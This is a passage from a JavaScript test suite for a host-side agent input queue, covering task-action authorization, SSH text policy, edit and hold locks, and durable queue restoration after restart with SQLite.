  assert.ok(rebound);
  await rebound();
  revoked = true;
  await assert.rejects(rebound(), /TASK_ACTION_AUTHORIZATION_EXPIRED/);
});

test('a remote edit keeps restorable auth bound to the stamped message', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  h.queue.orcaCoordinator().setExecutionPaused('edit-auth-remote', true);
  await h.queue.enqueue('edit-auth-remote', {
    clientId: 'queued',
    text: 'Original body',
    taskActionRequiresAuthorization: true,
    autoReviewUserText: 'Original body',
    origin: { kind: 'session', senderSessionId: 'sender', displayText: 'Original body' },
  });
  const coordinator = h.queue.orcaCoordinator();
  const [queued] = coordinator.getQueueControlSnapshot('edit-auth-remote').pendingQueue;
  const baseline = { senderSessionId: 'sender', senderClearedAt: null, senderClearBoundaryMs: null };
  bindTaskActionInput('edit-auth-remote', queued, tagLocalTaskActionDeliveryGuard(async () => {}, baseline));
  await runDeviceLinkInvokeContext({
    controllerDeviceId: 'phone', controllerPlatform: 'ios', channel: 'maker:input:update-text',
  }, () => h.queue.updateText('edit-auth-remote', 'queued', 'Edited body'));
  const updated = coordinator.getQueueControlSnapshot('edit-auth-remote').pendingQueue[0];
  const auth = readPersistedLocalTaskActionAuth('edit-auth-remote', updated);
  assert.ok(auth, 'edited remote message must keep restorable authorization');
  assert.equal(auth.senderSessionId, 'sender');
});

test('editing a remote task action stays fail-closed', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  h.queue.orcaCoordinator().setExecutionPaused('edit-remote', true);
  await h.queue.enqueue('edit-remote', {
    clientId: 'remote-task-action:r1',
    text: 'Remote body',
    taskActionRequiresAuthorization: true,
    origin: { kind: 'session', senderSessionId: 'peer::sender', displayText: 'Remote body' },
  });
  const coordinator = h.queue.orcaCoordinator();
  const [queued] = coordinator.getQueueControlSnapshot('edit-remote').pendingQueue;
  bindTaskActionInput('edit-remote', queued, async () => {});
  const edited = await h.queue.updateText('edit-remote', 'remote-task-action:r1', 'Remote edited');
  const guard = taskActionInputGuard('edit-remote', coordinator.getQueueControlSnapshot('edit-remote').pendingQueue[0]);
  assert.ok(guard);
  await assert.rejects(guard(), /TASK_ACTION_AUTHORIZATION_(EXPIRED|REQUIRED)/);
});

test('SSH text policy accepts ordinary prose and excludes session links from message content', () => {
  assert.doesNotThrow(() => assertSshPlainContent({ text: 'Read the product guide at https://example.test/guide' }));
  const sessionLink = 'cindy://session/example';
  assert.throws(() => assertSshPlainContent({ text: sessionLink }), { code: 'UNSUPPORTED_CAPABILITY' });
  assert.throws(() => assertSshPlainContent({ text: 'Plain text', persistedContent: JSON.stringify({ text: sessionLink }) }),
    { code: 'UNSUPPORTED_CAPABILITY' });
});

test('SSH text policy rejects references recognized by the queued attachment reader', () => {
  const text = 'Draft';
  assert.doesNotThrow(() => assertSshPlainContent({ text, persistedContent: JSON.stringify({ text, images: [], files: [] }) }));
  const fixtures = [
    { images: [{ url: 'fixture-image' }], files: [] },
    { images: [], files: [{ path: 'fixture-file' }] },
    { images: [{ url: 'fixture-image' }], files: [{ path: 'fixture-file' }] },
  ];
  for (const attachments of fixtures) {
    const input = { text, persistedContent: JSON.stringify({ text, ...attachments }) };
    assert.equal(collectQueuedAttachmentRefs(input).size, attachments.images.length + attachments.files.length);
    assert.throws(() => assertSshPlainContent(input), { code: 'UNSUPPORTED_CAPABILITY' });
  }
});

test('local text edits reuse the queued route without reading the session store', async t => {
  const sessionId = 'local-text-edit';
  let reads = 0;
  const harness = createHarness({
    readSession: async id => {
      reads++;
      return { id, status: 'active', agentKind: 'claude-code', workingDir: '/tmp', model: 'stored-model' };
    },
  });
  t.after(() => harness.queue.dispose());
  harness.queue.orcaCoordinator().setExecutionPaused(sessionId, true);
  await harness.queue.enqueue(sessionId, { clientId: 'queued', text: 'Original draft' });
  const readsBeforeEdit = reads;
  const saved = await harness.queue.updateText(sessionId, 'queued', 'Edited draft', { sessionRefDevices: { example: 'desktop' } });
  assert.equal(saved.pendingQueue[0].text, 'Edited draft');
  assert.equal(reads, readsBeforeEdit);
});

test('queued controls reject a replaced writer and edits reject another Host instance', async t => {
  const makeLease = () => ({ profile: 'test', assertCurrent() {} });
  let lease = makeLease();
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease } });
  t.after(() => h.queue.dispose());
  const id = 'original-writer';
  h.queue.orcaCoordinator().setExecutionPaused(id, true);
  await h.queue.enqueue(id, { clientId: 'row', text: 'original' });
  const initial = h.queue.projection(id);
  const host = initial.queueSnapshot.host;
  await assert.rejects(h.queue.updateText(id, 'row', 'wrong', undefined, 'other'), /QUEUE_EDIT_HOST_CHANGED/);
  assert.throws(() => h.queue.updateContent(id, 'row', { text: 'wrong' }, 'other'), /QUEUE_EDIT_HOST_CHANGED/);

  const entered = Promise.withResolvers();
  const release = Promise.withResolvers();
  const blocking = h.queue.sessionControlCommand(id, async () => { entered.resolve(); await release.promise; });
  await entered.promise;
  const attempts = [
    h.queue.updateText(id, 'row', 'stale', undefined, host),
    h.queue.updateContent(id, 'row', { text: 'stale' }, host),
    h.queue.setEditLock(id, 'row', true),
    h.queue.setInteractionLock(id, 'panel', true),
    h.queue.compactInput(id, { agentKind: 'claude-code' }),
  ].map(work => assert.rejects(work, /admission changed/));
  lease = makeLease();
  release.resolve();
  await Promise.all([blocking, ...attempts]);
  const projection = h.queue.projection(id);
  assert.deepEqual(projection.queueEditLocks, []);
  assert.deepEqual(projection.queueInteractionLocks, initial.queueInteractionLocks);
  assert.equal(projection.pendingQueue[0].text, 'original');
  assert.equal((await h.queue.updateText(id, 'row', 'accepted', undefined, host)).pendingQueue[0].text, 'accepted');
});

test('panel holders retire independently and a queued compact rechecks the original writer', async t => {
  const makeLease = () => ({ profile: 'test', assertCurrent() {} });
  let lease = makeLease();
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease } });
  t.after(() => h.queue.dispose());
  const id = 'compact-behind-panel';
  const first = new AbortController();
  const second = new AbortController();
  const set = (signal, locked) => h.queue.setDocumentPanelLock(id, signal, locked);
  await set(first.signal, true);
  await set(second.signal, true);
  first.abort();
  assert.deepEqual(h.queue.projection(id).queueInteractionLocks, ['pending-queue-panel']);
  await h.queue.compactInput(id, { agentKind: 'claude-code' });
  assert.equal(h.maker.getSession(id), null);
  lease = makeLease();
  second.abort();
  await waitFor(() => h.queue.projection(id).error?.includes('admission changed'));
  assert.deepEqual(h.queue.projection(id).queueInteractionLocks, []);
  assert.equal(h.maker.getSession(id), null);
});

test('native expansion rechecks admission in the serialized queue before changing the projection', async () => {
  const h = createHarness();
  let permitted = true;
  const queued = h.queue.setExpandedLocal('task-7', true, undefined, () => {
    if (!permitted) throw Error('writer retired');
  });
  permitted = false;
  await assert.rejects(queued, /writer retired/);
  assert.equal(h.queue.projection('task-7').queueExpanded, false);
  await assert.rejects(h.queue.setExpandedLocal('task-7', true, { expectedClearBoundaryMs: 123 }, () => {}));
  assert.equal(h.queue.projection('task-7').queueExpanded, false);
  assert.equal((await h.queue.setExpandedLocal('task-7', true, undefined, () => {})).queueExpanded, true);
});

test('setExpanded, setInteractionLock, setEditLock, clearSession update projection state', async () => {
  const h = createHarness();
  let proj = await h.queue.setExpanded('task-7', true);
  assert.equal(proj.queueExpanded, true);

  proj = await h.queue.setInteractionLock('task-7', 'lock-1', true);
  assert.deepEqual(proj.queueInteractionLocks, ['lock-1']);

  proj = await h.queue.setInteractionLock('task-7', 'lock-1', false);
  assert.deepEqual(proj.queueInteractionLocks, []);

  proj = await h.queue.setEditLock('task-7', 'msg-1', true);
  assert.deepEqual(proj.queueEditLocks, ['msg-1']);

  await enqueue(h, 'task-7', { clientId: 'a', text: 'first' });
  await enqueue(h, 'task-7', { clientId: 'b', text: 'second' });
  assert.equal(proj.pendingQueue.length, 0);
  proj = h.queue.projection('task-7');
  assert.equal(proj.pendingQueue.length, 1);

  proj = await h.queue.clearSession('task-7');
  assert.equal(proj.pendingQueue.length, 0);
});

test('persists error message and updates projection when turn fails', async () => {
  const h = createHarness();
  await enqueue(h, 'task-err', { clientId: 'u-1', text: 'will fail' });

  const session = h.maker.getSession('task-err');
  assert.ok(session);

  session.emit({ type: 'error', data: { message: 'Auth failed: 403' } });

  await waitFor(() => h.queue.projection('task-err').turnInProgress === false);

  const proj = h.queue.projection('task-err');
  assert.equal(proj.turnInProgress, false);
  assert.equal(proj.error, 'Auth failed: 403');

  const errorMessages = h.persisted.filter((m) => m.role === 'error');
  assert.equal(errorMessages.length, 1);
  assert.match(errorMessages[0].content.message, /Auth failed: 403/);
});

test('concurrent enqueue reserves the turn before asynchronous preparation', async () => {
  const h = createHarness();
  await Promise.all([
    h.queue.enqueue('task-1', { clientId: 'a', text: 'A' }),
    h.queue.enqueue('task-1', { clientId: 'b', text: 'B' }),
  ]);
  await waitFor(() => h.maker.getSession('task-1')?.sent.length === 1);
  assert.deepEqual(h.maker.sessions.get('task-1').sent, ['A']);
  assert.deepEqual(h.queue.projection('task-1').pendingQueue.map((item) => item.text), ['B']);
});

test('an admission read failure rejects input before acknowledging acceptance', async () => {
  const maker = createFakeMaker();
  let fail = true;
  ensureUnitOwner();
  const queue = createInputQueue({ getMaker: () => maker, hub: { publish() {} }, sent() {},
    readSession: async () => { if (fail) throw new Error('storage unavailable'); return { agentKind: 'claude-code' }; },
    admitLocalRoute: async () => {},
  });
  await assert.rejects(queue.enqueue('s', { clientId: 'a', text: 'A' }), /storage unavailable/);
  assert.equal(queue.projection('s').turnInProgress, false);
  assert.equal(queue.projection('s').pendingQueue.length, 0);
  fail = false;
  await queue.enqueue('s', { clientId: 'a', text: 'A' });
  await waitFor(() => maker.getSession('s')?.sent.length === 1);
  assert.deepEqual(maker.sessions.get('s').sent, ['A']);
});

test('stop during admission prevents a late model startup', async () => {
  const maker = createFakeMaker();
  let release;
  const gate = new Promise(resolve => { release = resolve; });
  ensureUnitOwner();
  const queue = createInputQueue({ getMaker: () => maker, hub: { publish() {} }, sent() {},
    readSession: async () => { await gate; return { agentKind: 'cc', workingDir: '/tmp' }; },
    admitLocalRoute: async () => {},
  });
  const enqueue = queue.enqueue('s', { clientId: 'a', text: 'first' });
  const stopped = queue.stop('s');
  release();
  await assert.rejects(enqueue, /cancelled before acceptance/);
  await stopped;
  assert.equal(maker.getSession('s'), null);
  assert.equal(queue.projection('s').turnInProgress, false);
});

test('deleting a task aborts its turn and prevents queued or later messages', async () => {
  const h = createHarness();
  await enqueue(h, 's', { clientId: 'a', text: 'first' });
  await enqueue(h, 's', { clientId: 'b', text: 'second' });
  const session = h.maker.getSession('s');
  await h.queue.disposeSession('s');
  session.emit({ type: 'done' });
  await h.queue.resume('s');
  assert.deepEqual(session.sent, ['first']);
  assert.equal(h.queue.projection('s').pendingQueue.length, 0);
  await assert.rejects(h.queue.enqueue('s', { text: 'late' }), /closed/);
});

test('restores persisted execution settings when the composer omits them', async () => {
  const h = createHarness({ readSession: async id => ({ id, agentKind: 'claude-code', model: 'stored',
    permissionMode: 'ask', effort: 'high', fastMode: false, planModeEnabled: true }) });
  await enqueue(h, 'settings', { clientId: 'next', text: 'continue' });
  const opts = h.maker.sessions.get('settings').options;
  assert.equal(opts.permissionMode, 'ask');
  assert.equal(opts.effort, 'high');
  assert.equal(opts.fastMode, false);
  assert.equal(opts.planMode, true);
  await h.queue.dispose();
});

test('restart restores a paused durable queue and deduplicates accepted input', async (t) => {
  t = lifoCleanup(t);
  const root = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-queue-'));
  let sqlite;
  const reopen = () => {
    sqlite = new Database(path.join(root, 'queue.sqlite'));
    sqlite.exec(`CREATE TABLE IF NOT EXISTS messages(client_id TEXT, session_id TEXT,
      PRIMARY KEY(session_id, client_id));
      CREATE TABLE IF NOT EXISTS agent_input_queue_snapshots(session_id TEXT PRIMARY KEY,
      payload TEXT NOT NULL, updated_at INTEGER NOT NULL);
      CREATE TABLE IF NOT EXISTS sessions(id TEXT PRIMARY KEY, active_turn_started_at INTEGER, last_turn_ended_at INTEGER,
      provider_id TEXT);
      INSERT OR IGNORE INTO sessions(id) VALUES ('durable')`);
    setCurrentDbClient({ drizzle: drizzle(sqlite) }, 'isolated-test');
  };
  t.after(() => { clearCurrentDbClient(); sqlite?.close(); rmSync(root, { recursive: true, force: true }); });
  reopen();
  const delivered = new Set();
  const deliveries = [];
  let failPersistedLookup = false;
  const persistence = {
    markStarted: markSessionTurnStartedDurable,
    markEnded: async (id, at) => { markSessionTurnEnded(id, at); await drainSessionActiveTurnWrites(id); },
    persistQueueSnapshot: saveAgentInputQueueSnapshot,
    loadQueueSnapshot: loadAgentInputQueueSnapshot,
    getPersistedClientIds: (id, clientIds) => {
      if (failPersistedLookup) throw new Error('persisted lookup unavailable');
      return getPersistedInputClientIds(id, clientIds);
    },
    persistMessage: async (id, row) => {
      if (row.role === 'user') {
        deliveries.push(row.clientId);
        sqlite.prepare('INSERT OR IGNORE INTO messages(session_id,client_id) VALUES (?,?)').run(id, row.clientId);
        delivered.add(row.clientId);
      }
    },
  };
  const first = createHarness(persistence);
  await first.queue.enqueue('durable', { clientId: 'a', text: 'already running' });
  await waitFor(() => delivered.has('a'));
  const pendingContent = JSON.stringify({ text: 'pending', images: [], files: [], slashCommandRanges: [] });
  await first.queue.enqueue('durable', { clientId: 'b', text: 'pending', persistedContent: pendingContent,
    chatMessage: { content: 'pending' } });
  failPersistedLookup = true;
  const duplicatePending = await first.queue.enqueue('durable', { clientId: 'b', text: 'replayed input' });
  assert.deepEqual(duplicatePending.pendingQueue.map(item => item.text), ['pending']);
  failPersistedLookup = false;
  await first.queue.dispose();
  clearCurrentDbClient();
  sqlite.close();
  reopen();

  const interrupted = sqlite.prepare('SELECT active_turn_started_at, last_turn_ended_at FROM sessions WHERE id=?').get('durable');
  assert.equal(typeof interrupted.active_turn_started_at, 'number');
  assert.equal(interrupted.last_turn_ended_at, null);

  const restarted = createHarness(persistence);
  try {
    const restored = await restarted.queue.getProjection('durable');
    assert.deepEqual(restored.pendingQueue.map(item => item.clientId), ['b']);
    assert.equal(restored.pendingQueue[0].chatMessage.content, 'pending');
    assert.equal(restored.pendingQueue[0].persistedContent, pendingContent);
    assert.equal(restored.queuePaused, true);
    assert.equal(restarted.maker.sessions.size, 0);
    const duplicateCommitted = await restarted.queue.enqueue('durable', { clientId: 'a', text: 'replayed input' });
    assert.deepEqual(duplicateCommitted.pendingQueue.map(item => item.clientId), ['b']);
    assert.equal(restarted.maker.sessions.size, 0);
    await restarted.queue.resume('durable');
    await waitFor(() => restarted.maker.getSession('durable')?.sent.length === 1);
    assert.deepEqual(restarted.maker.getSession('durable').sent, ['pending']);
    assert.deepEqual(deliveries, ['a', 'b']);
    assert.deepEqual(sqlite.prepare('SELECT client_id FROM messages ORDER BY rowid').all()
      .map(row => row.client_id), ['a', 'b']);
  } finally { await restarted.queue.dispose(); }
});

test('Host only blocks the same unfinished startup dispatch and lets the next head run', async t => {
  const id = 'startup-recovery';
  let rows = ['first', 'second'].map(clientId => ({
    clientId, text: clientId, persistedContent: clientId, hostAcceptedAtMs: Date.now(),
    chatMessage: { clientId, role: 'user', content: clientId }, createOpts: startupRow,
  }));
  let beforeAcceptance;
  const first = createHarness({
    loadQueueSnapshot: async () => rows,
    persistQueueSnapshot: async (_, items) => { rows = structuredClone(items); },
    persistMessage: async (_, row) => {
      if (row.role === 'user') beforeAcceptance = structuredClone(rows);
    },
  });
  t.after(() => first.queue.dispose());
  await first.queue.ensureQueueRestored(id);
  assert.equal(first.queue.resumeRestoredQueueForStartup(id), true);
  await waitFor(() => first.maker.getSession(id)?.sent.length === 1);
  const restart = async persisted => {
    const h = createHarness({
      loadQueueSnapshot: async () => structuredClone(beforeAcceptance),
      persistQueueSnapshot: async () => {},
      getPersistedClientIds: async () => new Set(persisted),
    });
    t.after(() => h.queue.dispose());
    await h.queue.ensureQueueRestored(id);
    return h;
  };
  const interrupted = await restart([]);
  assert.equal(interrupted.queue.resumeRestoredQueueForStartup(id), false);
  assert.equal((await interrupted.queue.getProjection(id)).queuePaused, true);
  assert.equal(interrupted.maker.getSession(id), null);
  const accepted = await restart(['first']);
  assert.equal(accepted.queue.resumeRestoredQueueForStartup(id), true);
  await waitFor(() => accepted.maker.getSession(id)?.sent.length === 1);
  assert.deepEqual(accepted.maker.getSession(id).sent, ['second']);
});

test('startup auto-resume unlocks unpaused pre-restart queue on Host while preserving explicit Stop pause', async t => {
  const root = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-startup-queue-'));
  let sqlite;
  const reopen = () => {
    sqlite = new Database(path.join(root, 'queue.sqlite'));
    sqlite.exec(`CREATE TABLE IF NOT EXISTS messages(client_id TEXT, session_id TEXT,
      PRIMARY KEY(session_id, client_id));
      CREATE TABLE IF NOT EXISTS agent_input_queue_snapshots(session_id TEXT PRIMARY KEY,
      payload TEXT NOT NULL, updated_at INTEGER NOT NULL);
      CREATE TABLE IF NOT EXISTS sessions(id TEXT PRIMARY KEY, active_turn_started_at INTEGER, last_turn_ended_at INTEGER,
      provider_id TEXT);
      INSERT OR IGNORE INTO sessions(id) VALUES ('unpaused'), ('user-stopped'), ('old-input')`);
    setCurrentDbClient({ drizzle: drizzle(sqlite) }, 'isolated-test');
  };
  t.after(() => { clearCurrentDbClient(); sqlite?.close(); rmSync(root, { recursive: true, force: true }); });
  reopen();
  const persistence = {
    persistQueueSnapshot: saveAgentInputQueueSnapshot,
    loadQueueSnapshot: loadAgentInputQueueSnapshotState,
    getPersistedClientIds: getPersistedInputClientIds,
    persistMessage: async (id, row) => {
      if (row.role === 'user') {
        sqlite.prepare('INSERT OR IGNORE INTO messages(session_id,client_id) VALUES (?,?)').run(id, row.clientId);
      }
    },
  };
  const first = createHarness(persistence);
  await first.queue.enqueue('unpaused', { clientId: 'u-1', text: 'running-u' });
  await waitFor(() => first.maker.getSession('unpaused')?.sent.length === 1);
  await first.queue.enqueue('unpaused', { clientId: 'u-2', text: 'queued-u' });

  await first.queue.enqueue('user-stopped', { clientId: 's-1', text: 'running-s' });
  await waitFor(() => first.maker.getSession('user-stopped')?.sent.length === 1);
  await first.queue.enqueue('user-stopped', { clientId: 's-2', text: 'queued-s' });
  await first.queue.stop('user-stopped', { keepQueue: true, pauseQueue: true });
  await first.queue.dispose();
  const { items } = await loadAgentInputQueueSnapshotState('unpaused');
  assert.equal(items.length, 1);
  await saveAgentInputQueueSnapshot('old-input', items.map(item => ({
    ...item, hostAcceptedAtMs: Date.now() - 90 * 24 * 60 * 60_000,
  })));
  clearCurrentDbClient();
  sqlite.close();
  reopen();

  const restarted = createHarness(persistence);
  try {
    await restarted.queue.ensureQueueRestored('unpaused');
    assert.equal(restarted.queue.resumeRestoredQueueForStartup('unpaused'), true);
    await waitFor(() => restarted.maker.getSession('unpaused')?.sent.length === 1);
    assert.deepEqual(restarted.maker.getSession('unpaused').sent, ['queued-u']);

    await restarted.queue.ensureQueueRestored('old-input');
    assert.equal(restarted.queue.resumeRestoredQueueForStartup('old-input'), false);
    const old = await restarted.queue.getProjection('old-input');
    assert.equal(old.queuePaused, true);
    assert.deepEqual(old.pendingQueue.map(item => item.clientId), ['u-2']);
    assert.equal(restarted.maker.getSession('old-input'), null);
    await restarted.queue.resume('old-input');
    await waitFor(() => restarted.maker.getSession('old-input')?.sent.length === 1);
    assert.deepEqual(restarted.maker.getSession('old-input').sent, ['queued-u']);

    await restarted.queue.ensureQueueRestored('user-stopped');
    assert.equal(restarted.queue.resumeRestoredQueueForStartup('user-stopped'), false);
    assert.equal(restarted.maker.getSession('user-stopped'), null);
    await restarted.queue.resume('user-stopped');
    await waitFor(() => restarted.maker.getSession('user-stopped')?.sent.length === 1);
    assert.deepEqual(restarted.maker.getSession('user-stopped').sent, ['queued-s']);
  } finally {
    await restarted.queue.dispose();
  }
});

test('host restores local task-action queued input across restart, revokes cleared sender, and keeps custom guards fail-closed', async t => {
  const root = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-local-task-action-'));
  let sqlite;
  const reopen = () => {
    sqlite = new Database(path.join(root, 'queue.sqlite'));
    sqlite.exec(`CREATE TABLE IF NOT EXISTS messages(client_id TEXT, session_id TEXT,
      PRIMARY KEY(session_id, client_id));
      CREATE TABLE IF NOT EXISTS agent_input_queue_snapshots(session_id TEXT PRIMARY KEY,
      payload TEXT NOT NULL, updated_at INTEGER NOT NULL);
      CREATE TABLE IF NOT EXISTS sessions(id TEXT PRIMARY KEY, source TEXT DEFAULT 'desktop',
      status TEXT DEFAULT 'active', cleared_at INTEGER, active_turn_started_at INTEGER, last_turn_ended_at INTEGER,
      provider_id TEXT, permission_mode TEXT DEFAULT 'bypassPermissions', plan_mode_enabled INTEGER DEFAULT 0);
      CREATE TABLE IF NOT EXISTS bot_session_links(session_id TEXT PRIMARY KEY, bot_id TEXT, role TEXT, route_key TEXT, archived_at INTEGER);
      CREATE TABLE IF NOT EXISTS bot_profiles(id TEXT PRIMARY KEY, status TEXT);
      CREATE TABLE IF NOT EXISTS orca_teams(id TEXT PRIMARY KEY, lead_session_id TEXT, status TEXT);
      CREATE TABLE IF NOT EXISTS orca_workers(id TEXT PRIMARY KEY, team_id TEXT, session_id TEXT);
      INSERT OR IGNORE INTO sessions(id, source, status) VALUES
        ('sender-ok', 'desktop', 'active'),
        ('sender-cleared', 'desktop', 'active'),
        ('target-ok', 'desktop', 'active'),
        ('target-revoked', 'desktop', 'active'),
        ('target-group', 'bot', 'active'),
        ('target-custom', 'desktop', 'active');
      INSERT OR IGNORE INTO bot_session_links(session_id, bot_id, role, archived_at) VALUES
        ('target-group', 'bot-1', 'group', NULL)`);
    setCurrentDbClient({ drizzle: drizzle(sqlite) }, 'isolated-test');
  };
  t.after(() => { clearCurrentDbClient(); sqlite?.close(); rmSync(root, { recursive: true, force: true }); });
  reopen();
  const persistence = {
    persistQueueSnapshot: saveAgentInputQueueSnapshot,
    loadQueueSnapshot: loadAgentInputQueueSnapshotState,
    getPersistedClientIds: getPersistedInputClientIds,
    persistMessage: async (id, row) => {
      if (row.role === 'user') {
        sqlite.prepare('INSERT OR IGNORE INTO messages(session_id,client_id) VALUES (?,?)').run(id, row.clientId);
      }
    },
  };
  const first = createHarness(persistence);
  const authorize = createDesktopTaskActionAuthorizer({
    input: () => ({
      key: 'auto-turn',
      ownerInput: false,
      automatic: true,
      permission: { permissionMode: 'bypassPermissions', planModeEnabled: false, isCurrent: () => true },
      boundary: 'runtime-1',
      clearBoundaryMs: null,
    }),
    getSession: () => undefined,
    confirm: async () => true,
  });
  const enqueueBusy = async targetId => {
    await first.queue.enqueue(targetId, { clientId: `${targetId}-running`, text: 'busy' });
    await waitFor(() => first.maker.getSession(targetId)?.sent.length === 1);
  };
  const sendLocalHandoff = async (senderId, targetId, clientId, text) => {
    await withToolCallAuthority(
      authorize,
      { sessionId: senderId, server: 'cindy_helper', tool: 'send_to_session', args: { target_session_id: targetId, message: text } },
      async () => {
        const liveGuard = captureTaskActionDeliveryGuard();
        assert.ok(liveGuard);
        const wrapped = copyLocalTaskActionDeliveryBaseline(async () => { await liveGuard(); }, liveGuard);
        await first.queue.enqueue(targetId, { clientId, text }, {
          validateTarget: async () => ({ ok: true, agentKind: 'claude-code', wakeKind: 'queued' }),
          taskActionDeliveryGuard: wrapped,
          origin: { kind: 'session', senderSessionId: senderId, displayText: text },
        });
      },
    );
  };

  await enqueueBusy('target-ok');
  await sendLocalHandoff('sender-ok', 'target-ok', 'handoff-ok', 'Rework PR #17299');

  await enqueueBusy('target-revoked');
  await sendLocalHandoff('sender-cleared', 'target-revoked', 'handoff-revoked', 'Should be revoked');
  await first.queue.enqueue('target-revoked', { clientId: 'owner-revoked', text: 'Owner follow-up' });

  await enqueueBusy('target-group');
  await sendLocalHandoff('sender-ok', 'target-group', 'handoff-group', 'Must not bypass group check');
  await first.queue.enqueue('target-group', { clientId: 'owner-group', text: 'Owner after group' });

  await enqueueBusy('target-custom');
  await first.queue.enqueue('target-custom', { clientId: 'handoff-custom', text: 'Custom guard cannot restore' }, {
    validateTarget: async () => ({ ok: true, agentKind: 'claude-code', wakeKind: 'queued' }),
    taskActionDeliveryGuard: async () => {},
    origin: { kind: 'session', senderSessionId: 'sender-ok', displayText: 'Custom guard cannot restore' },
  });
  await first.queue.enqueue('target-custom', { clientId: 'owner-custom', text: 'Owner after custom' });

  await first.queue.dispose();
  sqlite.prepare('UPDATE sessions SET cleared_at = ? WHERE id = ?').run(1_700_000_000_000, 'sender-cleared');
  clearCurrentDbClient();
  sqlite.close();
  reopen();

  const restarted = createHarness(persistence);
  try {
    await restarted.queue.ensureQueueRestored('target-ok');
    assert.equal(restarted.queue.resumeRestoredQueueForStartup('target-ok'), true);
    await waitFor(() => restarted.maker.getSession('target-ok')?.sent.length === 1);
    assert.match(restarted.maker.getSession('target-ok').sent[0], /sender-ok/);
    assert.match(restarted.maker.getSession('target-ok').sent[0], /Rework PR #17299/);

    await restarted.queue.ensureQueueRestored('target-revoked');
    assert.equal(restarted.queue.resumeRestoredQueueForStartup('target-revoked'), true);
    await waitFor(() => restarted.maker.getSession('target-revoked')?.sent.length === 1);
    assert.deepEqual(restarted.maker.getSession('target-revoked').sent, ['Owner follow-up']);

    await restarted.queue.ensureQueueRestored('target-group');
    assert.equal(restarted.queue.resumeRestoredQueueForStartup('target-group'), true);
    await waitFor(() => restarted.maker.getSession('target-group')?.sent.length === 1);
    assert.deepEqual(restarted.maker.getSession('target-group').sent, ['Owner after group']);

    await restarted.queue.ensureQueueRestored('target-custom');
    assert.equal(restarted.queue.resumeRestoredQueueForStartup('target-custom'), true);
    await waitFor(() => restarted.maker.getSession('target-custom')?.sent.length === 1);
    assert.deepEqual(restarted.maker.getSession('target-custom').sent, ['Owner after custom']);
  } finally {
    await restarted.queue.dispose();
  }
});

test('failed snapshot rejects acceptance and blocks dispatch until persistence recovers', async () => {
  let fail = true;
  const h = createHarness({ persistQueueSnapshot: async () => { if (fail) throw new Error('disk full'); } });
  const item = { clientId: 'save-first', text: 'must be durable' };
  await assert.rejects(h.queue.enqueue('s', item), /disk full/);
  await assert.rejects(h.queue.enqueue('s', item), /disk full/);
  assert.equal(h.maker.sessions.size, 0);
  assert.equal(h.queue.projection('s').queuePaused, true);
  fail = false;
  await h.queue.resume('s');
  await waitFor(() => h.maker.getSession('s')?.sent.length === 1);
  assert.deepEqual(h.maker.getSession('s').sent, ['must be durable']);
  await h.queue.dispose();
});

test('media protection sees a failed save and the unsaved item that still holds its media', async () => {
  let fail = true;
  const h = createHarness({ persistQueueSnapshot: async () => { if (fail) throw new Error('disk full'); } });
  const media = 'cindy-media://blob/' + 'a'.repeat(64) + '.png';
  await assert.rejects(h.queue.enqueue('s', { clientId: 'unsaved-media', text: media }), /disk full/);
  const failed = h.queue.mediaProtection();
  assert.equal(failed.failed, true);
  assert.ok(failed.texts.some(text => text.includes(media)));
  fail = false;
  await h.queue.resume('s');
  await waitFor(() => h.maker.getSession('s')?.sent.length === 1);
  const recovered = h.queue.mediaProtection();
  assert.equal(recovered.failed, false);
  assert.ok(recovered.revision > failed.revision);
  await h.queue.dispose();
});

test('a rejected queue mutation does not strand the queue', async () => {
  const h = createHarness();
  await enqueue(h, 'hold-reject', { clientId: 'a', text: 'first' });
  await enqueue(h, 'hold-reject', { clientId: 'b', text: 'second' });
  await waitFor(() => h.maker.sessions.get('hold-reject')?.sent.length === 1);
  await assert.rejects(
    h.queue.setHold('hold-reject', 'b', { expectedClearBoundaryMs: 987654 }),
    /REMOTE_OPTIMISTIC_INPUT_CLEARED/,
  );
  const session = h.maker.getSession('hold-reject');
  session.emit({ type: 'done' });
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(session.sent, ['first', 'second']);
  await h.queue.dispose();
});

test('a rejected queue write hands its dispatch holder back', async t => {
  let fail = false;
  const h = createHarness({ persistQueueSnapshot: async () => { if (fail) throw new Error('disk full'); } });
  t.after(() => h.queue.dispose());
  const id = 'write-failure-holder';
  await enqueue(h, id, { clientId: 'running', text: 'long job' });
  await enqueue(h, id, { clientId: 'queued', text: 'queued job' });
  fail = true;
  await assert.rejects(h.queue.updateContent(id, 'queued', { text: 'queued job, edited' }), /disk full/);
  fail = false;
  await h.queue.resume(id);
  assert.ok(!h.queue.projection(id).queueInteractionLocks.includes('execution-pause'),
    JSON.stringify(h.queue.projection(id)));
  const session = h.maker.getSession(id);
  session.emit({ type: 'done', data: {} });
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(session.sent, ['long job', 'queued job, edited']);
});

test('setHold pauses single messages and releases only the named one', async () => {
  const h = createHarness();
  const id = 'per-message-hold';
  await enqueue(h, id, { clientId: 'running', text: 'running' });
  await enqueue(h, id, { clientId: 'a', text: 'first' });
  await enqueue(h, id, { clientId: 'b', text: 'second' });
  await enqueue(h, id, { clientId: 'c', text: 'third' });
  const session = h.maker.getSession(id);
  await waitFor(() => session?.sent.length === 1);
  await h.queue.setHold(id, 'a');
  await h.queue.setHold(id, 'b');
  const held = () => h.queue.projection(id).pendingQueue.filter(item => item.held === true).map(item => item.clientId);
  assert.deepEqual(held(), ['a', 'b']);
  assert.equal(h.queue.projection(id).queueHoldPerMessage, true);
  await assert.rejects(h.queue.setHold(id, null, { releaseClientId: '' }), /releaseClientId/);
  session.emit({ type: 'done' });
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(session.sent, ['running', 'third']);
  await h.queue.setHold(id, null, { releaseClientId: 'b' });
  assert.deepEqual(held(), ['a']);
  session.emit({ type: 'done' });
  await waitFor(() => session.sent.length === 3);
  assert.deepEqual(session.sent, ['running', 'third', 'second']);
  await h.queue.setHold(id, null);
  assert.deepEqual(held(), []);
  await h.queue.dispose();
});

test('setHold re-asserts authorization inside the command that lands the hold', async () => {
